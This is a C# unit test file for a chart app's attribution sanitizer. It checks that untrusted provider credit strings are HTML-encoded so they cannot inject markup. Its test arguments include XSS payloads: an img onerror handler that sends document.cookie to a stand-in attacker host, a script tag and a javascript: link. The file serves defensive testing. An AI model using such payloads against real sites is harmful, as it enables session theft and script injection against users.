using OnaPlotter.Utilities;

namespace OnaPlotter.Tests;

/// <summary>
/// Pins the attribution-trust boundary that protects the chart's credit line
/// (it renders markup) from a hostile or buggy SK chart provider. A
/// regression in <see cref="AttributionSanitizer"/> would re-open an XSS
/// surface in the WASM origin.
/// </summary>
public class AttributionSanitizerTests
{
    [Test]
    public async Task Sanitize_TrustedString_PassesThrough()
    {
        // Built-in OSM / OpenSeaMap entries hardcoded in the WASM
        // bundle ship with clickable ODbL credits. Trusted = pass
        // through unchanged so the link still renders.
        const string trusted = "<a href=\"https://x\" target=\"_blank\">© OSM</a>";

        var result = AttributionSanitizer.Sanitize(trusted, trusted: true);

        await Assert.That(result).IsEqualTo(trusted);
    }

    [Test]
    public async Task Sanitize_UntrustedPlainAscii_PassesThroughReadably()
    {
        // The expected real-world SK-attribution value: a plain ASCII
        // credit. Round-trips visible so the helm sees what the
        // provider intended.
        const string plain = "(c) 2026 Acme Charts";

        var result = AttributionSanitizer.Sanitize(plain, trusted: false);

        await Assert.That(result).IsEqualTo("(c) 2026 Acme Charts");
    }

    [Test]
    public async Task Sanitize_UntrustedNonAscii_EncodedAsNumericEntity()
    {
        // WebUtility.HtmlEncode encodes non-ASCII as numeric character
        // references (e.g. © -> &#169;). Browsers render this as the
        // original glyph in textContent context - the helm sees ©
        // visually - but the source text shows the entity. Pin so a
        // future switch to a different encoder (which might leave
        // non-ASCII as raw UTF-8) is a visible test change rather
        // than a silent behaviour shift.
        const string plain = "© 2026 Acme Charts";

        var result = AttributionSanitizer.Sanitize(plain, trusted: false);

        await Assert.That(result).Contains("&#169;");
        await Assert.That(result).Contains("2026 Acme Charts");
    }

    // Without a tag, what a hostile one says is text like any other.
    [Test]
    [Arguments("<img src=x onerror=fetch('//attacker/'+document.cookie)>", "<img", "&lt;img")]
    [Arguments("<script>alert(1)</script>", "<script", "&lt;script")]
    // no link forms, so no javascript: URL to follow
    [Arguments("<a href=\"javascript:alert(1)\">click</a>", "<a ", "&lt;a")]
    public async Task Sanitize_UntrustedTag_IsEncoded(string hostile, string tag, string encoded)
    {
        var result = AttributionSanitizer.Sanitize(hostile, trusted: false);

        await Assert.That(result).DoesNotContain(tag);
        await Assert.That(result).Contains(encoded);
        // Quotes too, so that no attribute gets a value should a renderer
        // decode it once first.
        await Assert.That(result).DoesNotContain("'").And.DoesNotContain("\"");
    }

    [Test]
    [Arguments(null)]
    [Arguments("")]
    public async Task Sanitize_NullOrEmpty_ReturnsEmptyString(string? input)
    {
        // Null-safe so callers don't have to pre-guard. Empty string
        // out so a chart without a credit adds none.
        await Assert.That(AttributionSanitizer.Sanitize(input, trusted: false))
            .IsEqualTo("");
        await Assert.That(AttributionSanitizer.Sanitize(input, trusted: true))
            .IsEqualTo("");
    }
}
